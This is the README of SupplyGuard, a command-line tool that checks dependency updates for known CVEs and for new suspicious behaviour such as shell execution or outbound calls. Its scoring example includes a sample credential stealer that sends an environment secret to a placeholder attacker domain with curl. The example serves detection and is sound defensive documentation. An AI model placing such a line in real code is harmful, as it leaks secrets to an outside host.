# SupplyGuard

![Tests](https://github.com/socpankaj/SupplyGuard/actions/workflows/tests.yml/badge.svg)

A fast, lightweight CLI tool that protects CI/CD pipelines from malicious dependency updates and known vulnerabilities.

Supports **Python (PyPI)** and **Node.js (npm)** ecosystems. Zero required third-party dependencies.

---

## Two Distinct Scan Modes

SupplyGuard uses a different strategy depending on whether you have a before/after comparison available:

| Mode | What it checks | How fast | Best for |
|---|---|---|---|
| `full-scan` | **CVEs only** via OSV.dev | < 2 s (parallel OSV.dev queries, no downloads) | New projects, periodic audits |
| `scan` / `ci` | **CVEs + diff behavior** in parallel | 5–15 s (package downloads + CVE lookup overlap) | PR reviews, CI gates |

### Why different strategies?

**Full scan** has no "before" state — every `child_process` call in esbuild or every `subprocess` in requests would look suspicious. CVE lookup is objective: a known vulnerability either exists for that version or it doesn't. No heuristics, no false positives.

**Update scan** has both old and new versions. It can ask two distinct questions:
1. Did this bump **fix or introduce** a known CVE? (CVE layer)
2. Did the new version **add behavior** that wasn't in the old version? (diff layer)

---

## How It Works

### full-scan (CVE mode)

```
Dependency files
(requirements.txt / package.json / …)
         │
         ▼
  [ reader.py ]    ── Reads all listed packages and versions
         │
         ▼
  [ cve.py ]       ── Parallel /v1/query calls to OSV.dev
         │              Up to 8 workers (ThreadPoolExecutor)
         │              24-hour local cache
         ▼
   INTRODUCED / FIXED / PERSISTENT CVEs per package
         │
         ▼
   Exit 0 (pass) or 1 (blocked)
```

### scan / ci (CVE + diff mode)

```
Git diff
         │
         ▼
  [ detector.py ]  ── Detects changed packages from diff
         │
         ├──────────────────────────┐
         ▼                          ▼  (parallel)
  [ fetcher.py ]             [ cve.py ]
  Downloads old + new        Queries OSV.dev for old
  versions in parallel       AND new versions — one
  Caches at                  batch call alongside
  ~/.supply_guard/cache/     the package download
         │                          │
         └──────────────────────────┘
         ▼
  [ diff.py ]      ── Unified diff between old and new source
         │              Strips tests / docs / build artifacts
         ▼
  [ risk.py ]      ── Three-pass behavior-change scoring:
         │              Pass 1: Novelty filter (skip if pattern in old version)
         │              Pass 2: Context modifiers (build tools, trusted domains)
         │              Pass 3: Combination bonuses (eval+base64, network+env, …)
         ▼
  [ context.py ]   ── KNOWN_BUILD_TOOLS, KNOWN_HTTP_CLIENTS, TRUSTED_DOMAINS
         ▼
  [ llm.py ]       ── Optional LLM analysis (diff score ≥ 6 only)
         ▼
  [ slack.py ]     ── Alerts for HIGH / CRITICAL findings
         ▼
   Exit 0 (pass) or 1 (blocked)
```

---

## Features

- **CVE lookup** — queries [OSV.dev](https://osv.dev) (free, no API key) for known vulnerabilities per package version
- **CVE comparison** — for update scans, classifies each CVE as `INTRODUCED`, `FIXED`, or `PERSISTENT` across the version bump
- **Behavior-change detection** — only scores diff patterns **newly introduced** in the new version, never patterns already in the old version
- **Context-aware scoring** — build tools (esbuild, webpack, tailwindcss) and HTTP clients (axios, requests) are never falsely flagged
- **Combination bonuses** — `eval` + `base64`, `network` + `env`, `postinstall` + `http` score higher than each alone
- **Confidence scores** — 0–100% based on novelty, category diversity, and combo hits
- **Parallel execution** — CVE lookup runs alongside package downloads (zero extra latency in scan mode)
- **24-hour CVE cache** — repeat scans of same versions are instant (`~/.supply_guard/cache/cve/`)
- **Package source cache** — downloaded tarballs cached at `~/.supply_guard/cache/`
- **Noise filtering** — diffs exclude `tests/`, `docs/`, `dist/`, `build/`, minified files
- **Risk levels** — LOW / MEDIUM / HIGH / CRITICAL with configurable CI fail threshold
- **Optional LLM analysis** — pluggable backend (OpenAI, Anthropic, Ollama)
- **Slack alerts** — webhook payload for HIGH / CRITICAL findings
- **Windows compatible** — UTF-8 output, `npm.cmd` detection, Windows path handling
- **CI/CD ready** — exits `0` (pass) or `1` (blocked), works in GitHub Actions / GitLab CI

---

## Installation

**Requirements:** Python 3.9+, `git` in PATH, `npm` in PATH (for npm package scanning in `scan`/`diff-only` modes)

SupplyGuard is installed directly from GitHub — it is not published on PyPI.

### Option 1 — Clone and install (recommended for local use)

```bash
git clone https://github.com/socpankaj/SupplyGuard.git
cd SupplyGuard
pip install -e .

# With YAML config file support
pip install -e ".[yaml]"

# With LLM backend support
pip install -e ".[openai]"      # OpenAI
pip install -e ".[anthropic]"   # Anthropic Claude
pip install -e ".[all]"         # Everything
```

### Option 2 — Install directly from GitHub (recommended for CI/CD)

```bash
# Latest from main branch
pip install git+https://github.com/socpankaj/SupplyGuard.git

# Pin to a specific commit (recommended for reproducible pipelines)
pip install git+https://github.com/socpankaj/SupplyGuard.git@0bd1bfe
```

Verify:
```bash
supply-guard --version
# supply-guard 0.1.0
```

---

## Commands

| Command | Strategy | When to use |
|---|---|---|
| `supply-guard scan` | CVE + diff | Scan dependency changes in a PR / branch |
| `supply-guard ci` | CVE + diff | Same as `scan` but exits `1` on findings (for pipelines) |
| `supply-guard full-scan` | CVE only | Audit all dependencies without git (< 2 s) |
| `supply-guard diff-only` | CVE + diff | Manually inspect one package version pair |

---

## Quick Start

### Scanning a pull request (scan / ci mode)

```bash
# Inside a git repo, on a feature branch
supply-guard scan                   # compare to main (default)
supply-guard scan --base develop    # compare to a different base branch
supply-guard ci --fail-on high      # exit 1 if HIGH or CRITICAL found
supply-guard ci --fail-on critical  # exit 1 only on CRITICAL
supply-guard scan --json            # output results as JSON
supply-guard scan --workers 4       # limit parallel download threads (default: 6)
supply-guard -v scan                # verbose / debug logging
```

### First-time CVE audit (full-scan mode)

```bash
# Audit all dependencies in the current directory — no git, no downloads
supply-guard full-scan

# Audit a specific project
supply-guard full-scan --path ./my-project

# Only show HIGH and above
supply-guard full-scan --min-severity high

# Fail CI if any HIGH CVE is found
supply-guard full-scan --fail-on high
```

### Inspecting a single package manually

```bash
# PyPI — shows CVE comparison + diff behavior
supply-guard diff-only requests 2.28.0 2.32.0 pypi
supply-guard diff-only cryptography 38.0.0 42.0.0 pypi

# npm
supply-guard diff-only lodash 4.17.20 4.17.21 npm
supply-guard diff-only axios 1.4.0 1.5.0 npm
```

### With Slack alerts and LLM analysis

```bash
supply-guard ci \
  --fail-on high \
  --slack-webhook https://hooks.slack.com/services/XXX/YYY/ZZZ \
  --llm-backend anthropic
```

---

## Sample Output

### full-scan (CVE mode)

```
SupplyGuard full-scan (CVE mode) — /home/user/my-project

  Found 24 packages  (18 PyPI, 6 npm)

  Querying OSV.dev for known vulnerabilities...

  ────────────────────────────────────────────────────────
  requests  2.6.0  (pypi)
    ■ GHSA-9wx4-h78v-vm56  [MEDIUM]  Requests Session object does not verify after redirect
      Fix available: upgrade to 2.32.0
    ■ CVE-2023-32681        [MEDIUM]  Requests forwards proxy-authorization to destination
      Fix available: upgrade to 2.31.0

  ────────────────────────────────────────────────────────
  cryptography  38.0.0  (pypi)
    ■ GHSA-3ww4-gg4f-jr7f  [HIGH]  Bleichenbacher timing attack
      Fix available: upgrade to 42.0.0

  ────────────────────────────────────────────────────────
  lodash  4.17.21  (npm)
    Clean — no known vulnerabilities

  ──────────────────────────────────────────────────────────────
  FULL SCAN SUMMARY  (CVE mode)
  ──────────────────────────────────────────────────────────────
  Total packages   : 24
  With CVEs        : 3
  HIGH             : 1
  MEDIUM           : 2
  Elapsed          : 1.4s  (parallel OSV.dev queries)
  Fail threshold   : HIGH
  ACTION: BLOCKED (1 package has CVEs at or above threshold)
```

### scan / ci (CVE + diff mode)

```
SupplyGuard — scanning 2 dependency change(s)

  -> cryptography (pypi)  41.0.0 -> 42.0.0
  -> lodash (npm)         4.17.20 -> 4.17.21

Fetching packages + CVE data...
Analyzing diffs...

  ────────────────────────────────────────────────────────
  Package  : cryptography  (pypi)
  Change   : 41.0.0 -> 42.0.0

  CVE status  :
    FIXED      GHSA-3ww4-gg4f-jr7f  [HIGH]  Bleichenbacher timing attack

  Diff analysis: No new suspicious behavior
    (3 patterns skipped — already in old version)

  Risk     : [LOW]   Score: 0
  Confidence: 0%
  Action   : PASS

  ────────────────────────────────────────────────────────
  Package  : evil-sdk  (npm)
  Change   : 1.0.0 -> 1.0.1

  CVE status  : Clean — no known vulnerabilities

  Diff analysis: NEW behavior detected
    • shell command execution
    • environment variable access
    • base64 decoding
    • potential credential exfiltration  [combo]

  Risk     : [HIGH]   Score: 8
  Confidence: 74%
  Action   : BLOCKED
```

---

## Scan Modes Explained

### `full-scan` — CVE-only (fast, zero false positives)

Reads dependency files directly, queries OSV.dev for each package in parallel (up to 8 workers), and reports known vulnerabilities. No package downloading, no heuristic analysis.

- **< 2 seconds** for any number of packages
- **Zero false positives** — only reports known CVEs with published IDs
- **No git required** — works on any directory
- Shows `fixed_in` version so you know exactly what to upgrade to

```bash
supply-guard full-scan --path .
supply-guard full-scan --fail-on high --min-severity medium
```

### `scan` / `ci` — CVE + diff (thorough, catches novel threats)

Detects changed packages from git diff, then runs two analyses **in parallel**:

1. **CVE lookup** — queries OSV.dev for both the old and new version, classifies each CVE:
   - `INTRODUCED` — CVE exists in new version but not old (bad, drives CI fail)
   - `FIXED` — CVE was in old version, absent in new (good — bump resolved it)
   - `PERSISTS` — CVE exists in both versions (informational)

2. **Diff analysis** — downloads old and new package source, diffs them, applies three-pass behavior scoring:
   - Pass 1: Novelty filter — skip any pattern already in old version
   - Pass 2: Context modifiers — zero score for build tools / HTTP clients doing expected things
   - Pass 3: Combination bonuses — multiple suspicious categories together score higher

The final risk level is `MAX(diff_level, introduced_cve_level)`.

- **Catches novel malware** with no CVE yet (diff layer)
- **Catches known vulnerabilities** in the new version (CVE layer)
- **Recognizes good bumps** that fix CVEs (shows FIXED)
- Requires git history and `npm` / `pip` for package downloads

```bash
supply-guard ci --fail-on high --base main
```

### `diff-only` — single package manual inspection

Fetches both versions and runs the full CVE + diff pipeline for one package. CVE lookup and package download run in parallel.

```bash
supply-guard diff-only lodash 4.17.20 4.17.21 npm
```

---

## CI/CD Integration

SupplyGuard integrates into any pipeline via exit codes: `0` = pass, `1` = blocked. No PyPI account or registry needed — install directly from GitHub.

### GitHub Actions

```yaml
# .github/workflows/supply-guard.yml
name: Supply Chain Scan

on:
  pull_request:
    paths:
      - "requirements*.txt"
      - "poetry.lock"
      - "package*.json"

jobs:
  scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          fetch-depth: 0          # required — SupplyGuard needs git history to diff

      - uses: actions/setup-python@v5
        with:
          python-version: "3.12"

      - name: Install SupplyGuard
        run: pip install git+https://github.com/socpankaj/SupplyGuard.git

      - name: Scan dependency changes
        env:
          SUPPLY_GUARD_SLACK_WEBHOOK: ${{ secrets.SLACK_WEBHOOK }}
        run: supply-guard ci --fail-on high --base origin/main
```

> **Tip:** Pin to a specific commit for fully reproducible pipelines:
> ```yaml
> run: pip install git+https://github.com/socpankaj/SupplyGuard.git@0bd1bfe
> ```

### GitLab CI

```yaml
supply-chain-scan:
  stage: test
  image: python:3.12-slim
  before_script:
    - apt-get update -q && apt-get install -y git nodejs npm
    - pip install git+https://github.com/socpankaj/SupplyGuard.git
  script:
    - supply-guard ci --fail-on high --base origin/main
  rules:
    - changes:
        - requirements*.txt
        - poetry.lock
        - package*.json
```

### Periodic CVE audit (scheduled job)

```yaml
# Run every night — no git diff needed, just checks for new CVEs
- name: Nightly CVE audit
  run: supply-guard full-scan --path . --fail-on high
```

---

## Configuration

`config.yaml` is loaded automatically from the current directory. Override any value with a CLI flag.

```yaml
# config.yaml
base_branch: "main"        # branch to diff against (scan/ci mode)
fail_on: "high"            # medium | high | critical

slack_webhook: ""          # or set SUPPLY_GUARD_SLACK_WEBHOOK env var
slack_alert_levels:
  - HIGH
  - CRITICAL

llm:
  backend: "none"          # openai | anthropic | ollama | none
  model: ""                # leave blank for backend default

max_workers: 6             # parallel download threads (scan mode)
```

Pass a custom path with `--config path/to/config.yaml`.

---

## Environment Variables

| Variable | Description |
|---|---|
| `SUPPLY_GUARD_SLACK_WEBHOOK` | Slack incoming webhook URL |
| `SUPPLY_GUARD_LLM_BACKEND` | LLM backend (`openai`, `anthropic`, `ollama`, `none`) |
| `OPENAI_API_KEY` | Required for OpenAI backend |
| `ANTHROPIC_API_KEY` | Required for Anthropic backend |
| `OLLAMA_URL` | Ollama base URL (default: `http://localhost:11434`) |

---

## CVE Data Source

Vulnerability data comes from [OSV.dev](https://osv.dev) — Google's open-source vulnerability database. It aggregates CVEs from:

- GitHub Advisory Database (GHSA)
- NVD (National Vulnerability Database)
- PyPI Advisory Database
- npm Advisory Database
- And many more

**No API key required.** Data is fetched via the public REST API and cached locally for 24 hours.

### CVE cache

```
~/.supply_guard/cache/cve/{ecosystem}_{name}_{version}.json
```

```bash
# Clear CVE cache (forces fresh lookups)
rm -rf ~/.supply_guard/cache/cve/

# Windows
rmdir /s /q %USERPROFILE%\.supply_guard\cache\cve
```

---

## Diff-Mode Risk Scoring

This section covers how the `scan` / `ci` diff analysis layer works. Full-scan uses CVE lookup only and does not apply these scores.

### Score thresholds

| Score | Level | Default CI behaviour |
|---|---|---|
| 0–2 | LOW | Pass |
| 3–5 | MEDIUM | Pass |
| 6–9 | HIGH | **Fail** |
| 10+ | CRITICAL | **Fail** |

### Three-pass scoring engine

#### Pass 1 — Novelty filter

Before a pattern is scored, the engine checks whether it already appeared in the **old version** source. If it did, the pattern is skipped. Only patterns **absent from the old source** contribute to the score.

A package that has always used `child_process` will never be flagged for it, even if that line appears in the diff.

#### Pass 2 — Context modifiers

Newly introduced patterns can have their score reduced or zeroed based on package role:

| Context | Categories zeroed |
|---|---|
| Known build tool (esbuild, webpack, rollup, vite, tailwindcss, @swc/core, typescript, jest, …) | `shell_exec`, `fs_access`, `fs_write`, `env_access`, `native_code` |
| Known HTTP client (axios, requests, node-fetch, httpx, got, …) | `http_outbound` |
| HTTP call targets a trusted domain (github.com, npmjs.org, amazonaws.com, …) | `http_outbound` score reduced |

#### Pass 3 — Combination bonuses

Certain category pairs indicate a specific attack pattern:

| Combination | Bonus | Attack pattern |
|---|---|---|
| `code_exec` + `obfuscation` | +4 | Obfuscated code execution |
| `http_outbound` + `env_access` | +3 | Credential exfiltration |
| `install_script` + `http_outbound` | +4 | Install-time network backdoor |
| `shell_exec` + `http_outbound` | +3 | Remote code execution |
| `code_exec` + `shell_exec` | +3 | Chained execution |

### Confidence score

Each diff result includes a confidence percentage (0–100%):

- Base: proportional to score
- +20 if old source was available (novelty filter was active)
- +10 per distinct category hit
- +15 per combo rule triggered

A finding with `confidence: 92%` means the pattern was verified absent from the old version and multiple independent signals agree.

### Example — clean patch (LOW)

```python
# A bug fix with no suspicious additions
def add(a, b):
    # Fixed overflow
    return (a + b) & 0xFFFFFFFF
```
Score: **0 → LOW → PASS**

### Example — credential stealer (CRITICAL)

```js
const { exec } = require('child_process');              // +3  shell_exec (new)
const key = Buffer.from(process.env.SECRET, 'base64');  // +2  env_access
                                                        // +2  obfuscation
exec(`curl https://evil.io/?k=${key}`);                 // +2  http_outbound (unknown domain)
                                                        // +3  shell_exec+http combo
                                                        // +3  env_access+http combo
```
Score: **17 → CRITICAL → BLOCKED — Confidence: 95%**

---

## Real-World Attack Patterns Detected

| Attack | Detection layer | Signal |
|---|---|---|
| Known vulnerable version | CVE | OSV.dev advisory ID + CVSS score |
| postinstall backdoor (curl) | Diff | `install_script` + `http_outbound` combo |
| Credential stealer | Diff | `shell_exec` + `env_access` + `obfuscation` |
| Data exfiltration | Diff | `code_exec` + `obfuscation` + `http_outbound` |
| Python reverse shell | Diff | `shell_exec` + `http_outbound` + `obfuscation` |
| Obfuscated dropper | Diff | `code_exec` + `obfuscation` combo |
| CVE introduced by bump | CVE | appears in new version, absent from old |
| CVE fixed by bump | CVE | absent from new version, was in old |

---

## Project Structure

```
supply_guard/
├── core/
│   ├── cve.py         # OSV.dev client — batch CVE lookup, 24h cache, compare_cve()
│   ├── detector.py    # Git diff parser — extracts changed packages
│   ├── reader.py      # Dependency file reader — for full-scan mode
│   ├── fetcher.py     # PyPI (.tar.gz) + npm (npm pack) downloader + package cache
│   ├── diff.py        # Diff engine: git --no-index with Python difflib fallback
│   ├── risk.py        # Three-pass behavior-change scoring engine
│   ├── context.py     # Knowledge base: build tools, HTTP clients, trusted domains
│   └── llm.py         # Optional LLM analysis (OpenAI / Anthropic / Ollama)
├── integrations/
│   └── slack.py       # Slack webhook alerts
└── cli.py             # CLI entry point (scan, ci, full-scan, diff-only)

tests/
├── test_cve.py        # 35 tests — CVE parsing, OSV API (mocked), cache, compare_cve
├── test_detector.py   #  7 tests — diff parsing for all 4 file formats
├── test_risk.py       # 32 tests — novelty filter, context, combos, confidence, CI fail
└── test_diff.py       #  9 tests — diff generation and noise filtering

config.yaml            # Default configuration
setup.py               # pip-installable, zero required deps
```

---

## Cache

```
~/.supply_guard/
├── cache/
│   ├── {ecosystem}_{name}_{version}/   # extracted package source (scan mode)
│   └── cve/
│       └── {ecosystem}_{name}_{version}.json   # CVE results, 24h TTL
```

```bash
# Clear everything
rm -rf ~/.supply_guard/cache/

# Clear only CVE cache (force fresh OSV lookups)
rm -rf ~/.supply_guard/cache/cve/

# Windows
rmdir /s /q %USERPROFILE%\.supply_guard\cache
```

---

## LLM Analysis (Optional)

Only triggered when a package's diff score is **≥ 6** (HIGH or CRITICAL). Never runs for clean or LOW/MEDIUM packages.

```bash
# OpenAI
export OPENAI_API_KEY=sk-...
supply-guard ci --llm-backend openai --llm-model gpt-4o-mini

# Anthropic Claude
export ANTHROPIC_API_KEY=sk-ant-...
supply-guard ci --llm-backend anthropic

# Local Ollama (no API key needed)
supply-guard ci --llm-backend ollama --llm-model llama3
```

The LLM receives: package name, version change, diff score, matched rule descriptions, combo hits, confidence percentage, and a 1500-character excerpt of the added diff lines. Returns:

```json
{
  "verdict": "MALICIOUS",
  "confidence": "HIGH",
  "reason": "Encodes and exfiltrates environment variables on install",
  "recommendation": "BLOCK"
}
```

---

## Running Tests

```bash
pip install pytest
pytest tests/ -v
```

Expected: **83 passed**

All CVE tests run against mocked HTTP — no network calls during `pytest`.

---

## Exit Codes

| Code | Meaning |
|---|---|
| `0` | All packages passed (below fail threshold) |
| `1` | One or more packages blocked (CVE or diff score at or above threshold) |
| `2` | No dependency files found (full-scan mode only) |

---

## Limitations

- **CVE coverage** — OSV.dev covers the vast majority of known vulnerabilities for PyPI and npm, but very new CVEs may not yet be indexed. There is typically a delay of hours to days after public disclosure.
- **Novel malware** — the diff engine catches unknown/zero-day attack patterns, but a sufficiently obfuscated payload with no matching keywords can evade heuristics. Enable the LLM backend for higher-risk environments.
- **Source-only** — only inspects package source code. Packages that download and execute payloads at runtime (after install) are not fully covered.
- **npm scoped packages** — `@scope/name` format is fully supported, but `npm pack` must be available for diff-mode fetching.
- **full-scan is CVE-only** — heuristic diff analysis is not available without a git baseline. Use `scan` / `ci` for behavior detection.

---

## License

MIT
